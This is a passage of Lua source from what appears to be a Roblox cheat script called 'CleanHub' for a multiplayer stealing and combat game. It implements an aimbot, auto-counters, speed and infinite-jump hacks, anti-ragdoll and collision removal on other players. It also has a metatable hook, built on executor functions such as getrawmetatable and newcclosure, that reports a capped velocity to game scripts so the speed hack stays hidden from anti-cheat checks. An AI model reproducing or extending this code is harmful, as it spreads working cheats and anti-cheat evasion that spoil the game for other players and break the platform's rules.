		BatBypass.refresh()
		Config.request()
		return BatBypass.engineOn
	end
	function BatBypass.stop()
		if BatBypass.mode=="V1"then
			if State.batAimbotToggled then
				pcall(Aimbot.stop)
			end
		end
		stopEngines()
		BatBypass.refresh()
		Config.request()
	end
	function BatBypass.toggle()
		if BatBypass.isOn()then
			BatBypass.stop()
		else
			BatBypass.start()
		end
	end
	function BatBypass.setMode(mode)
		if mode~="V1"and mode~="V2"and mode~="V3"then
			return
		end
		if mode==BatBypass.mode then
			BatBypass.refresh()
			return
		end
		local wasOn=BatBypass.isOn()
		if wasOn then
			BatBypass.stop()
		end
		BatBypass.mode=mode
		State.batBypassMode=mode
		if wasOn then
			BatBypass.start()
		else
			BatBypass.refresh()
		end
		Config.request()
	end
	function BatBypass.cycleMode(direction)
		local index=table.find(MODES,BatBypass.mode)or 2
		index=(index-1+(direction or 1))%#MODES+1
		BatBypass.setMode(MODES[index])
	end
	BatBypass.stopEngines=stopEngines
end
do
	local function findEquippedBat()
		local char=LP.Character
		if not char then
			return nil
		end
		local backpack=LP:FindFirstChildOfClass("Backpack")
		for _,name in ipairs(BAT_COUNTER_SLAP_LIST)do
			local tool=char:FindFirstChild(name)or backpack and backpack:FindFirstChild(name)
			if tool then
				return tool
			end
		end
		for _,child in ipairs(char:GetChildren())do
			if child:IsA("Tool")and child.Name:lower():find("bat")then
				return child
			end
		end
		if backpack then
			for _,child in ipairs(backpack:GetChildren())do
				if child:IsA("Tool")and child.Name:lower():find("bat")then
					return child
				end
			end
		end
		return nil
	end
	local function activateBatAgainstTarget(tool,targetCharacter)
		local humanoid=targetCharacter:FindFirstChildOfClass("Humanoid")
		if tool.Parent~=targetCharacter then
			if humanoid then
				pcall(function()
					humanoid:EquipTool(tool)
				end)
			end
			task.wait(0.05)
		end
		local remote=tool:FindFirstChildOfClass("RemoteEvent")or tool:FindFirstChildOfClass("RemoteFunction")
		if remote and remote:IsA("RemoteEvent")then
			pcall(function()
				remote:FireServer()
			end)
			task.wait(0.15)
			pcall(function()
				remote:FireServer()
			end)
		else
			pcall(function()
				tool:Activate()
			end)
			task.wait(0.15)
			pcall(function()
				tool:Activate()
			end)
		end
	end
	BatCounter.start=function()
		if Conns.batCounter then
			return
		end
		Conns.batCounter=RunService.Heartbeat:Connect(function()
			if not State.batCounterEnabled then
				return
			end
			if State.batCounterDebounce then
				return
			end
			local char=LP.Character
			if not char then
				return
			end
			local humanoid=char:FindFirstChildOfClass("Humanoid")
			if not humanoid then
				return
			end
			local state=humanoid:GetState()
			if state==Enum.HumanoidStateType.Physics
				or state==Enum.HumanoidStateType.Ragdoll
				or state==Enum.HumanoidStateType.FallingDown then
				State.batCounterDebounce=true
				task.spawn(function()
					local equippedBat=findEquippedBat()
					if equippedBat then
						activateBatAgainstTarget(equippedBat,char)
					end
					task.wait(0.5)
					State.batCounterDebounce=false
				end)
			end
		end)
	end
	BatCounter.stop=function()
		if Conns.batCounter then
			Conns.batCounter:Disconnect()
			Conns.batCounter=nil
		end
		State.batCounterDebounce=false
	end
end
local MEDUSA_COOLDOWN=25
local function findMedusa()
	local c=LP.Character
	if not c then
		return nil
	end
	for _,t in ipairs(c:GetChildren())do
		if t:IsA("Tool")then
			local n=t.Name:lower()
			if n:find("medusa")or n:find("head")or n:find("stone")then
				return t
			end
		end
	end
	local bp=LP:FindFirstChild("Backpack")
	if bp then
		for _,t in ipairs(bp:GetChildren())do
			if t:IsA("Tool")then
				local n=t.Name:lower()
				if n:find("medusa")or n:find("head")or n:find("stone")then
					return t
				end
			end
		end
	end
	return nil
end
local function useMedusaCounter()
	if State.medusaDebounce then
		return
	end
	if tick()-State.medusaLastUsed<MEDUSA_COOLDOWN then
		return
	end
	local c=LP.Character
	if not c then
		return
	end
	State.medusaDebounce=true
	local med=findMedusa()
	if not med then
		State.medusaDebounce=false
		return
	end
	if med.Parent~=c then
		local hum2=c:FindFirstChildOfClass("Humanoid")
		if hum2 then
			hum2:EquipTool(med)
		end
	end
	pcall(function()
		med:Activate()
	end)
	State.medusaLastUsed=tick()
	State.medusaDebounce=false
end
local function onAnchorChanged(part)
	return part:GetPropertyChangedSignal("Anchored"):Connect(function()
		if part.Anchored and part.Transparency==1 then
			useMedusaCounter()
		end
	end)
end
Medusa.setup=function(char)
	Medusa.stop()
	if not char then
		return
	end
	for _,part in ipairs(char:GetDescendants())do
		if part:IsA("BasePart")then
			table.insert(Conns.anchor,onAnchorChanged(part))
		end
	end
	table.insert(Conns.anchor,char.DescendantAdded:Connect(function(part)
		if part:IsA("BasePart")then
			table.insert(Conns.anchor,onAnchorChanged(part))
		end
	end))
end
Medusa.stop=function()
	for _,c2 in pairs(Conns.anchor)do
		pcall(function()
			c2:Disconnect()
		end)
	end
	Conns.anchor={}
end
do
	local function movementBlocked(hum)
		local state=hum:GetState()
		return hum.PlatformStand or state==Enum.HumanoidStateType.Physics
			or state==Enum.HumanoidStateType.Ragdoll or state==Enum.HumanoidStateType.FallingDown
	end
	local function routeSpeed()
		return(State.laggerEnabled or State.laggerCarryEnabled)and State.laggerSpeed or State.normalSpeed
	end
	local function steer(hum,root,target,speed)
		local offset=target-root.Position
		local flat=Vector3.new(offset.X,0,offset.Z)
		local unit=flat.Magnitude>0 and flat.Unit or Vector3.zero
		hum:Move(unit,false)
		root.AssemblyLinearVelocity=Vector3.new(unit.X*speed,root.AssemblyLinearVelocity.Y,unit.Z*speed)
	end
	local function startRoute(enabledKey,phaseKey,connKey,refKey,first,second)
		if Conns[connKey]then
			Conns[connKey]:Disconnect()
		end
		State[phaseKey]=1
		Conns[connKey]=RunService.Heartbeat:Connect(function()
			if not State[enabledKey]then
				return
			end
			local char=LP.Character
			if not char then
				return
			end
			local root=char:FindFirstChild("HumanoidRootPart")
			local hum=char:FindFirstChildOfClass("Humanoid")
			if not root or not hum then
				return
			end
			if movementBlocked(hum)then
				hum:Move(Vector3.zero,false)
				return
			end
			local speed=routeSpeed()
			if State[phaseKey]==1 then
				if(Vector3.new(first.X,root.Position.Y,first.Z)-root.Position).Magnitude<1 then
					State[phaseKey]=2
					steer(hum,root,second,speed)
					return
				end
				steer(hum,root,first,speed)
			elseif State[phaseKey]==2 then
				if(Vector3.new(second.X,root.Position.Y,second.Z)-root.Position).Magnitude<1 then
					hum:Move(Vector3.zero,false)
					root.AssemblyLinearVelocity=Vector3.zero
					State[enabledKey]=false
					if Conns[connKey]then
						Conns[connKey]:Disconnect()
						Conns[connKey]=nil
					end
					State[phaseKey]=1
					if UI.stack[refKey]then
						UI.stack[refKey].setOn(false)
					end
					if UI.toggles[refKey]then
						UI.toggles[refKey](false)
					end
					return
				end
				steer(hum,root,second,speed)
			end
		end)
	end
	local function stopRoute(phaseKey,connKey,refKey)
		if Conns[connKey]then
			Conns[connKey]:Disconnect()
			Conns[connKey]=nil
		end
		State[phaseKey]=1
		local char=LP.Character
		local hum=char and char:FindFirstChildOfClass("Humanoid")
		if hum then
			hum:Move(Vector3.zero,false)
		end
		if UI.stack[refKey]then
			UI.stack[refKey].setOn(false)
		end
	end
	AutoPlay.startLeft=function()
		startRoute("autoLeftEnabled","autoLeftPhase","autoLeft","autoLeft",POS.L1,POS.L2)
	end
	AutoPlay.startRight=function()
		startRoute("autoRightEnabled","autoRightPhase","autoRight","autoRight",POS.R1,POS.R2)
	end
	AutoPlay.stopLeft=function()
		stopRoute("autoLeftPhase","autoLeft","autoLeft")
		if UI.toggles.autoLeft then
			UI.toggles.autoLeft(false)
		end
	end
	AutoPlay.stopRight=function()
		stopRoute("autoRightPhase","autoRight","autoRight")
		if UI.toggles.autoRight then
			UI.toggles.autoRight(false)
		end
	end
end
AntiRagdoll.start=function()
	if AntiRagdoll.Connection then
		return
	end
	AntiRagdoll.Enabled=true
	AntiRagdoll.Connection=RunService.Heartbeat:Connect(function()
		if not AntiRagdoll.Enabled then
			return
		end
		local char=LP.Character
		if not char then
			return
		end
		local hum=char:FindFirstChildOfClass("Humanoid")
		local root=char:FindFirstChild("HumanoidRootPart")
		if not hum or not root or hum.Health<=0 then
			return
		end
		if State.dropEnabled then
			return
		end
		local state=hum:GetState()
		local now=tick()
		if state==Enum.HumanoidStateType.Physics or
		   state==Enum.HumanoidStateType.Ragdoll or
		   state==Enum.HumanoidStateType.FallingDown then
			if now-AntiRagdoll.ResetCooldown>0.15 then
				AntiRagdoll.ResetCooldown=now
				pcall(function()
					hum:ChangeState(Enum.HumanoidStateType.GettingUp)
					root.Velocity=Vector3.zero
					root.RotVelocity=Vector3.zero
					root.AssemblyLinearVelocity=Vector3.zero
					root.AssemblyAngularVelocity=Vector3.zero
					for _,obj in ipairs(char:GetDescendants())do
						if obj:IsA("Motor6D")then
							obj.Enabled=true
						end
						if obj:IsA("Constraint")then
							obj.Enabled=true
						end
					end
					workspace.CurrentCamera.CameraSubject=hum
					local PM=LP.PlayerScripts:FindFirstChild("PlayerModule")
					if PM then
						local CM=require(PM:FindFirstChild("ControlModule"))
						if CM then
							CM:Enable()
						end
					end
					hum.AutoRotate=true
					hum.PlatformStand=false
					hum.Sit=false
				end)
			end
		end
	end)
end
AntiRagdoll.stop=function()
	AntiRagdoll.Enabled=false
	if AntiRagdoll.Connection then
		AntiRagdoll.Connection:Disconnect()
		AntiRagdoll.Connection=nil
	end
	AntiRagdoll.ResetCooldown=0
end
local function keyName(k)
	return k and k.Name or"Unknown"
end
function Config.build()
	return{
		uiScale=uiScalePercent,
		buttonScale=buttonScalePercent,
		stealScale=stealScalePercent,
		playerESP=State.playerEspEnabled,
		normalSpeed=State.normalSpeed,
		carrySpeed=State.carrySpeed,
		laggerSpeed=State.laggerSpeed,
		lagguerSpeed=State.laggerCarrySpeed,
		stealRadius=Steal.settings.StealRadius,
		autoStealEnabled=Steal.settings.AutoStealEnabled,
		stealMode=Steal.settings.Mode,
		autoLeftEnabled=State.autoLeftEnabled,
		autoRightEnabled=State.autoRightEnabled,
		batAimbotEnabled=State.batAimbotToggled,
		batBypassEnabled=State.batBypassEnabled,
		batBypassMode=BatBypass.mode,
		batBypassSpeed=State.batBypassSpeed,
		infJump=State.infJumpEnabled,
		antiRagdoll=State.antiRagdollEnabled,
		antiLag=State.antiLagEnabled,
		potatoGraphics=State.potatoGraphicsEnabled,
		hideButtons=State.hideButtons,
		editMode=State.editMode,
		guiVisible=State.guiVisible,
		aimbotSpeed=State.aimbotSpeed,
		aimbotLaggerSpeed=State.aimbotLaggerSpeed,
		autoSwing=State.autoSwingEnabled,
		autoCarry=State.autoCarryEnabled,
		medusaCounter=State.medusaCounterEnabled,
		batCounter=State.batCounterEnabled,
		autoTpDown=State.autoTpDownEnabled,
		tpHeight=State.autoTpDownHeight,
		speedToggled=State.speedToggled,
		laggerEnabled=State.laggerEnabled,
		lagguerSpeedEnabled=State.laggerCarryEnabled,
		lockUI=State.uiLocked,
		animPack=Anim.current,
		skyTheme=Sky.current,
		theme=Theme.i,
		keys={
			speed=keyName(Keys.speed),lagger=keyName(Keys.lagger),
			autoLeft=keyName(Keys.autoLeft),autoRight=keyName(Keys.autoRight),
			aimbot=keyName(Keys.aimbot),drop=keyName(Keys.drop),tpDown=keyName(Keys.tpDown),
			guiHide=keyName(Keys.guiHide),
			instaReset=keyName(Keys.instaReset),
			batBypass=keyName(Keys.batBypass),
			batBypassMode=keyName(Keys.batBypassMode),
			infJump=keyName(Keys.infJump),
		},
	}
end
function Config.writeNow()
	if Config.resetting or Config.loading then
		return true
	end
	local built,cfg=pcall(Config.build)
	if not built then
		return false
	end
	local encodedOk,encoded=pcall(function()
		return HttpService:JSONEncode(cfg)
	end)
	if not encodedOk then
		return false
	end
	if encoded==Config.lastSaved then
		return true
	end
	if Files.write(Config.file,encoded)then
		Config.lastSaved=encoded
		return true
	end
	return false
end
Config.save=function(force)
	if Config.resetting or Config.loading then
		return true
	end
	if force then
		return Config.writeNow()
	end
	if Config.saveQueued then
		return true
	end
	Config.saveQueued=true
	task.delay(0.6,function()
		Config.saveQueued=false
		if not(Config.resetting or Config.loading)then
			Config.writeNow()
		end
	end)
	return true
end
Config.load=function()
	local raw=Files.read(Config.file)
	if not raw then
		return false
	end
	local decoded,cfg=pcall(function()
		return HttpService:JSONDecode(raw)
	end)
	if not decoded or type(cfg)~="table"then
		return false
	end
	Config.loading=true
	local function restore(label,fn)
		local ok,err=pcall(fn)
		return ok
	end
	local function numberInRange(value,minimum,maximum)
		return type(value)=="number"and value==value
			and value~=math.huge and value~=-math.huge
			and value>=minimum and value<=maximum
	end
	restore("scales and Player ESP",function()
		if type(cfg.uiScale)=="number"then
			setUIScaleValue(cfg.uiScale)
		end
		if type(cfg.buttonScale)=="number"then
			setButtonScaleValue(cfg.buttonScale)
		end
		if type(cfg.stealScale)=="number"then
			setStealScaleValue(cfg.stealScale)
		end
		if cfg.playerESP==true then
			setPlayerEsp(true)
		end
	end)
	restore("speed and numeric values",function()
		if numberInRange(cfg.normalSpeed,0.01,500)then
			State.normalSpeed=cfg.normalSpeed
			if UI.inputs.normal then
				UI.inputs.normal.Text=tostring(cfg.normalSpeed)
			end
		end
		if numberInRange(cfg.carrySpeed,0.01,500)then
			State.carrySpeed=cfg.carrySpeed
			if UI.inputs.carry then
				UI.inputs.carry.Text=tostring(cfg.carrySpeed)
			end
		end
		if numberInRange(cfg.laggerSpeed,0.01,500)then
			State.laggerSpeed=cfg.laggerSpeed
			if UI.inputs.lagger then
				UI.inputs.lagger.Text=tostring(cfg.laggerSpeed)
			end
		end
		if numberInRange(cfg.lagguerSpeed,0,500)then
			State.laggerCarrySpeed=cfg.lagguerSpeed
			if UI.inputs.laggerCarry then
				UI.inputs.laggerCarry.Text=tostring(cfg.lagguerSpeed)
			end
		end
		if numberInRange(cfg.stealRadius,5,300)then
			Steal.settings.StealRadius=math.floor(cfg.stealRadius+0.5)
		end
		if numberInRange(cfg.tpHeight,1,500)then
			State.autoTpDownHeight=cfg.tpHeight
			if UI.inputs.tpHeight and not UI.inputs.tpHeight:IsFocused()then
				UI.inputs.tpHeight.Text=tostring(State.autoTpDownHeight)
			end
		end
		if type(cfg.aimbotSpeed)=="number"then
			State.aimbotSpeed=math.clamp(math.floor(cfg.aimbotSpeed+0.5),8,120)
			if Perf.aimSpeedBox then
				Perf.aimSpeedBox.Text=tostring(State.aimbotSpeed)
			end
		end
		if type(cfg.aimbotLaggerSpeed)=="number"then
			State.aimbotLaggerSpeed=math.clamp(math.floor(cfg.aimbotLaggerSpeed+0.5),8,120)
			if Perf.aimLaggerSpeedBox then
				Perf.aimLaggerSpeedBox.Text=tostring(State.aimbotLaggerSpeed)
			end
		end
	end)
	restore("key bindings",function()
		if type(cfg.keys)~="table"then
			return
		end
		local function k(name,fallback)
			local ok,kc=pcall(function()
				return Enum.KeyCode[name]
			end)
			return(ok and kc)or fallback
		end
		Keys.speed=k(cfg.keys.speed,Keys.speed)
		Keys.lagger=k(cfg.keys.lagger,Keys.lagger)
		Keys.autoLeft=k(cfg.keys.autoLeft,Keys.autoLeft)
		Keys.autoRight=k(cfg.keys.autoRight,Keys.autoRight)
		Keys.aimbot=k(cfg.keys.aimbot,Keys.aimbot)
		Keys.drop=k(cfg.keys.drop,Keys.drop)
		Keys.tpDown=k(cfg.keys.tpDown,Keys.tpDown)
		Keys.guiHide=k(cfg.keys.guiHide,Keys.guiHide)
		Keys.instaReset=k(cfg.keys.instaReset,Keys.instaReset)
		Keys.batBypass=k(cfg.keys.batBypass,Keys.batBypass)
		Keys.batBypassMode=k(cfg.keys.batBypassMode,Keys.batBypassMode)
		Keys.infJump=k(cfg.keys.infJump,Keys.infJump)
		for name,btn in pairs(UI.keybinds)do
			if Keys[name]then
				btn.Text=getKeyDisplayName(Keys[name])
			end
		end
	end)
	restore("color theme",function()
		if numberInRange(cfg.theme,1,#Theme.list)and math.floor(cfg.theme)~=Theme.i then
			applyMenuBackground(math.floor(cfg.theme))
		end
	end)
	restore("lock and visibility",function()
		State.uiLocked=cfg.lockUI==true
		if UI.toggles.lockUI then
			UI.toggles.lockUI(State.uiLocked)
		end
		refreshHeaderLock()
		State.hideButtons=cfg.hideButtons==true
		if Perf.setHideVisual then
			Perf.setHideVisual(State.hideButtons)
		end
		Perf.applyHideButtons(State.hideButtons)
		State.editMode=cfg.editMode==true and not State.uiLocked
		if Perf.setEditVisual then
			Perf.setEditVisual(State.editMode)
		end
		State.guiVisible=cfg.guiVisible~=false
		fadeMenu(State.guiVisible)
	end)
	restore("Auto Steal mode",function()
		if cfg.stealMode=="V1"or cfg.stealMode=="V2"then
			Steal.setMode(cfg.stealMode)
		end
		Steal.invalidate()
		if UI.inputs.stealRadius then
			UI.inputs.stealRadius.Text=tostring(Steal.settings.StealRadius)
		end
	end)
	restore("Auto Steal",function()
		if cfg.autoStealEnabled==true then
			if UI.toggles.autoSteal then
				UI.toggles.autoSteal(true)
			end
			Steal.start()
		end
	end)
	restore("Auto Bat / Auto Left / Auto Right",function()
		if cfg.batAimbotEnabled==true then
			State.batAimbotToggled=true
			if UI.stack.aimbot then
				UI.stack.aimbot.setOn(true)
			end
			if UI.menuToggles.aimbot then
				UI.menuToggles.aimbot(true)
			end
			pcall(Aimbot.start)
		elseif cfg.autoLeftEnabled==true then
			State.autoLeftEnabled=true
			if UI.stack.autoLeft then
				UI.stack.autoLeft.setOn(true)
			end
			AutoPlay.startLeft()
		elseif cfg.autoRightEnabled==true then
			State.autoRightEnabled=true
			if UI.stack.autoRight then
				UI.stack.autoRight.setOn(true)
			end
			AutoPlay.startRight()
		end
	end)
	restore("Bat Bypass",function()
		if type(cfg.batBypassSpeed)=="number"then
			State.batBypassSpeed=math.clamp(math.floor(cfg.batBypassSpeed+0.5),1,200)
			if Perf.batBypassSpeedBox then
				Perf.batBypassSpeedBox.Text=tostring(State.batBypassSpeed)
			end
		end
		if cfg.batBypassMode=="V1"or cfg.batBypassMode=="V2"or cfg.batBypassMode=="V3"then
			BatBypass.mode=cfg.batBypassMode
			State.batBypassMode=cfg.batBypassMode
		end
		if cfg.batBypassEnabled==true and BatBypass.mode~="V1"and not State.batAimbotToggled then
			BatBypass.start()
		else
			BatBypass.refresh()
		end
	end)
	restore("Infinite Jump",function()
		State.infJumpEnabled=cfg.infJump==true
		if UI.toggles.infJump then
			UI.toggles.infJump(State.infJumpEnabled)
		end
	end)
	restore("Anti Ragdoll",function()
		State.antiRagdollEnabled=cfg.antiRagdoll==true
		if UI.toggles.antiRagdoll then
			UI.toggles.antiRagdoll(State.antiRagdollEnabled)
		end
		if State.antiRagdollEnabled then
			AntiRagdoll.start()
		else
			AntiRagdoll.stop()
		end
	end)
	restore("combat and visual toggles",function()
		State.autoSwingEnabled=cfg.autoSwing~=false
		State.autoCarryEnabled=cfg.autoCarry==true
		if UI.toggles.autoCarry then
			UI.toggles.autoCarry(State.autoCarryEnabled)
		end
		if Perf.setSwingVisual then
			Perf.setSwingVisual(State.autoSwingEnabled)
		end
		State.potatoGraphicsEnabled=cfg.potatoGraphics==true
		if Perf.setPotatoVisual then
			Perf.setPotatoVisual(State.potatoGraphicsEnabled)
		end
		if State.potatoGraphicsEnabled then
			Perf.enablePotato()
		else
			Perf.disablePotato()
		end
		State.antiLagEnabled=cfg.antiLag==true
		if UI.toggles.antiLag then
			UI.toggles.antiLag(State.antiLagEnabled)
		end
		if State.antiLagEnabled then
			Perf.enableAntiLag()
		else
			Perf.disableAntiLag()
		end
		State.medusaCounterEnabled=cfg.medusaCounter==true
		if UI.toggles.medusaCounter then
			UI.toggles.medusaCounter(State.medusaCounterEnabled)
		end
		if State.medusaCounterEnabled then
			Medusa.setup(LP.Character)
		else
			Medusa.stop()
		end
		State.batCounterEnabled=cfg.batCounter==true
		if UI.toggles.batCounter then
			UI.toggles.batCounter(State.batCounterEnabled)
		end
		if State.batCounterEnabled then
			BatCounter.start()
		else
			BatCounter.stop()
		end
	end)
	restore("Auto TP Down and speed modes",function()
		State.autoTpDownEnabled=cfg.autoTpDown==true
		if UI.toggles.autoTpDown then
			UI.toggles.autoTpDown(State.autoTpDownEnabled)
		end
		if State.autoTpDownEnabled then
			TpDown.startAuto()
		else
			TpDown.stopAuto()
		end
		local restoreLagCarry=cfg.lagguerSpeedEnabled==true
		local restoreLagNormal=not restoreLagCarry and cfg.laggerEnabled==true
		local restoreCarry=not restoreLagCarry and not restoreLagNormal and cfg.speedToggled==true
		State.speedToggled=restoreCarry
		State.laggerEnabled=restoreLagNormal
		State.laggerCarryEnabled=restoreLagCarry
		if UI.stack.carrySpeed then
			UI.stack.carrySpeed.setOn(State.speedToggled)
		end
		if UI.stack.lagger then
			UI.stack.lagger.setOn(State.laggerEnabled)
		end
		if UI.stack.lagguerSpeed then
			UI.stack.lagguerSpeed.setOn(State.laggerCarryEnabled)
		end
		Speed.refreshLabel()
	end)
	restore("Sky Theme",function()
		if type(cfg.skyTheme)=="string"and Sky.isValid(cfg.skyTheme)then
			Sky.apply(cfg.skyTheme)
			if UI.skyLabel then
				UI.skyLabel.Text=displayModeName(Sky.current)
			end
		end
	end)
	restore("Anim Pack",function()
		local pack=type(cfg.animPack)=="string"and cfg.animPack or"OFF"
		if pack=="OFF"then
			Anim.stop()
		else
			task.spawn(function()
				task.wait(0.5)
				pcall(Anim.start,pack)
				Config.trySave(true)
			end)
		end
	end)
	local snapOk,snapshot=pcall(function()
		return HttpService:JSONEncode(Config.build())
	end)
	if snapOk then
		Config.lastSaved=snapshot
	end
	Config.loading=false
	return true
end
local function setupChar(char)
	task.wait(0.1)
	local humanoid=char:WaitForChild("Humanoid",5)
	local rootPart=char:WaitForChild("HumanoidRootPart",5)
	if not humanoid or not rootPart then
		return
	end
	if VelHook then
		pcall(VelHook.hook,char)
	end
	local head=char:FindFirstChild("Head")
	if head then
		local oldBB=head:FindFirstChild("CleanHubBB")
		if oldBB then
			oldBB:Destroy()
		end
		local bb=Instance.new("BillboardGui",head)
		bb.Name="CleanHubBB"
		bb.Size=UDim2.new(0,200,0,58)
		bb.StudsOffset=Vector3.new(0,2.5,0)
		bb.AlwaysOnTop=true
		local tagLbl=Instance.new("TextLabel",bb)
		tagLbl.Name="CleanHubTag"
		tagLbl.Size=UDim2.new(1,0,0,28)
		tagLbl.Position=UDim2.new(0,0,0,0)
		tagLbl.BackgroundTransparency=1
		tagLbl.Text="/cleanhubb"
		tagLbl.TextColor3=WHITE_PURE
		tagLbl.Font=Enum.Font.GothamBlack
		tagLbl.TextSize=22
		tagLbl.TextStrokeTransparency=1
		tagLbl.TextXAlignment=Enum.TextXAlignment.Center
		tagLbl.TextYAlignment=Enum.TextYAlignment.Center
		local tagGrad=Instance.new("UIGradient",tagLbl)
		tagGrad.Name="TagGradient"
		tagGrad.Rotation=90
		tagGrad.Color=ColorSequence.new({
			ColorSequenceKeypoint.new(0,Color3.fromRGB(255,60,72)),
			ColorSequenceKeypoint.new(0.15,Color3.fromRGB(255,60,72)),
			ColorSequenceKeypoint.new(0.9,Color3.fromRGB(120,0,14)),
			ColorSequenceKeypoint.new(1,Color3.fromRGB(120,0,14)),
		})
		local tagRim=Instance.new("UIStroke",tagLbl)
		tagRim.Name="TagRim"
		tagRim.ApplyStrokeMode=Enum.ApplyStrokeMode.Contextual
		tagRim.Color=Color3.fromRGB(0,0,0)
		tagRim.Thickness=2
		tagRim.Transparency=0
		local speedBillLbl=Instance.new("TextLabel",bb)
		speedBillLbl.Name="SpeedBillLbl"
		speedBillLbl.Size=UDim2.new(1,0,0,28)
		speedBillLbl.Position=UDim2.new(0,0,0,28)
		speedBillLbl.BackgroundTransparency=1
		speedBillLbl.Text="0.0"
		speedBillLbl.TextColor3=WHITE_PURE
		speedBillLbl.Font=Enum.Font.GothamBlack
		speedBillLbl.TextSize=20
		speedBillLbl.TextStrokeTransparency=1
		speedBillLbl.TextXAlignment=Enum.TextXAlignment.Center
		speedBillLbl.TextYAlignment=Enum.TextYAlignment.Center
		local speedGrad=Instance.new("UIGradient",speedBillLbl)
		speedGrad.Rotation=90
		speedGrad.Color=ColorSequence.new(Color3.fromRGB(255,255,255),Color3.fromRGB(255,150,160))
		local speedRim=Instance.new("UIStroke",speedBillLbl)
		speedRim.ApplyStrokeMode=Enum.ApplyStrokeMode.Contextual
		speedRim.Color=Color3.fromRGB(40,0,6)
		speedRim.Thickness=1.6
		Theme.paint(bb)
	end
	AntiRagdoll.stop()
	if State.antiRagdollEnabled then
		task.wait(0.5)
		AntiRagdoll.start()
	end
	if State.medusaCounterEnabled then
		Medusa.setup(char)
	end
	if State.batAimbotToggled then
		Aimbot.stop()
		task.wait(0.2)
		pcall(Aimbot.start)
	end
	if State.batCounterEnabled then
		task.wait(0.3)
		BatCounter.start()
	end
	if State.autoTpDownEnabled then
		task.wait(0.3)
		TpDown.startAuto()
	end
end
RunService.Stepped:Connect(function()
	for _,player in ipairs(Players:GetPlayers())do
		if player~=LP and player.Character then
			for _,descendant in ipairs(player.Character:GetDescendants())do
				if descendant:IsA("BasePart")then
					descendant.CanCollide=false
				end
			end
		end
	end
end)
VelHook.state={hooked=false,roots=setmetatable({},{__mode="k"})}
VelHook.isSuspended=function()
	return State.batAimbotToggled==true or State.batBypassEnabled==true or State.dropEnabled==true
		or State.autoLeftEnabled==true or State.autoRightEnabled==true
		or next(VelHook.flags)~=nil
end
VelHook.hook=function(character)
	local hook=VelHook.state
	hook.roots=setmetatable({},{__mode="k"})
	if not character then
		return nil
	end
	local root=character:WaitForChild("HumanoidRootPart",5)
	if not root then
		return nil
	end
	hook.roots[root]=true
	if hook.hooked then
		return root
	end
	if type(getrawmetatable)~="function"or type(setreadonly)~="function"
		or type(newcclosure)~="function"or type(checkcaller)~="function"then
		return root
	end
	pcall(function()
		local metatable=getrawmetatable(root)
		if not metatable then
			return
		end
		local oldIndex=rawget(metatable,"__index")
		if type(oldIndex)~="function"and type(oldIndex)~="table"then
			return
		end
		local function original(object,key)
			if type(oldIndex)=="function"then
				return oldIndex(object,key)
			end
			return oldIndex[key]
		end
		setreadonly(metatable,false)
		metatable.__index=newcclosure(function(object,key)
			if not checkcaller()and hook.roots[object]
				and(key=="AssemblyLinearVelocity"or key=="Velocity")
				and not VelHook.isSuspended()then
				local real=original(object,key)
				if real and real.Magnitude>20 then
					return real.Unit*20
				end
				return real
			end
			return original(object,key)
		end)
		setreadonly(metatable,true)
		hook.hooked=true
	end)
	return root
end
VelHook.read=function(root)
	local roots=VelHook.state.roots
	local wasHooked=roots[root]
	if wasHooked then
		roots[root]=nil
	end
	local velocity=root.AssemblyLinearVelocity
	if wasHooked then
		roots[root]=wasHooked
	end
	return velocity
end
LP.CharacterAdded:Connect(setupChar)
if LP.Character then
	task.spawn(function()
		setupChar(LP.Character)
	end)
end
do
	-- Infinite Jump (logica de MVP): TAP = cada salto da impulso · HOLD = mantener sube sin parar
	-- Funciona con teclado (Space), control (ButtonA) y boton de salto movil
	local JUMP_POWER=55
	local MIN_VELOCITY=35
	local FALL_CLAMP=-120
	local GAMEPADS={
		Enum.UserInputType.Gamepad1,
		Enum.UserInputType.Gamepad2,
		Enum.UserInputType.Gamepad3,
		Enum.UserInputType.Gamepad4,
	}
	local held={keyboard=false,gamepad=false,touch=false}
	local watchedButtons={}
	local function getParts()
		local character=LP.Character
		local hum=character and character:FindFirstChildOfClass("Humanoid")
		local root=character and character:FindFirstChild("HumanoidRootPart")
		return hum,root
	end
	local function isGamepad(input)
		return input.UserInputType.Name:match("^Gamepad")~=nil
	end
	local function gamepadJumpDown()
		if held.gamepad then
			return true
		end
		for _,pad in ipairs(GAMEPADS)do
			local ok,down=pcall(function()
				return UIS:IsGamepadButtonDown(pad,Enum.KeyCode.ButtonA)
			end)
			if ok and down then
				return true
			end
		end
		return false
	end
	local function jumpHeld(hum)
		if held.keyboard or held.touch then
			return true
		end
		if not UIS:GetFocusedTextBox()and UIS:IsKeyDown(Enum.KeyCode.Space)then
			return true
		end
		if gamepadJumpDown()then
			return true
		end
		return hum.Jump==true
	end
	local function onJumpRequest()
		if not State.infJumpEnabled then
			return
		end
		local _,root=getParts()
		if root then
			pcall(function()
				local v=root.AssemblyLinearVelocity
				root.AssemblyLinearVelocity=Vector3.new(v.X,JUMP_POWER,v.Z)
			end)
		end
	end
	local function onStep()
		if not State.infJumpEnabled then
			return
		end
		local hum,root=getParts()
		if not hum or not root or hum.Health<=0 then
			return
		end
		local v=root.AssemblyLinearVelocity
		if jumpHeld(hum)then
			if v.Y<MIN_VELOCITY then
				root.AssemblyLinearVelocity=Vector3.new(v.X,JUMP_POWER,v.Z)
			end
		elseif v.Y<FALL_CLAMP then
			root.AssemblyLinearVelocity=Vector3.new(v.X,FALL_CLAMP,v.Z)
		end
	end
	InfJump.resetHold=function()
		held.keyboard=false
		held.gamepad=false
		held.touch=false
	end
	InfJump.toggle=function()
		State.infJumpEnabled=not State.infJumpEnabled
		if UI.toggles.infJump then
			UI.toggles.infJump(State.infJumpEnabled)
		end
		if not State.infJumpEnabled then
			InfJump.resetHold()
		end
		Config.request()
	end
	UIS.JumpRequest:Connect(onJumpRequest)
	UIS.InputBegan:Connect(function(input)
		if input.KeyCode==Enum.KeyCode.Space and input.UserInputType==Enum.UserInputType.Keyboard then
			if not UIS:GetFocusedTextBox()then
				held.keyboard=true
			end
		elseif input.KeyCode==Enum.KeyCode.ButtonA and isGamepad(input)then
			held.gamepad=true
		end
	end)
	UIS.InputEnded:Connect(function(input)
		if input.KeyCode==Enum.KeyCode.Space and input.UserInputType==Enum.UserInputType.Keyboard then
			held.keyboard=false
		elseif input.KeyCode==Enum.KeyCode.ButtonA and isGamepad(input)then
			held.gamepad=false
		end
	end)
	UIS.GamepadDisconnected:Connect(function()
		held.gamepad=false
	end)
	local function watchButton(object)
		if not object or object.Name~="JumpButton"or not object:IsA("GuiButton")then
			return
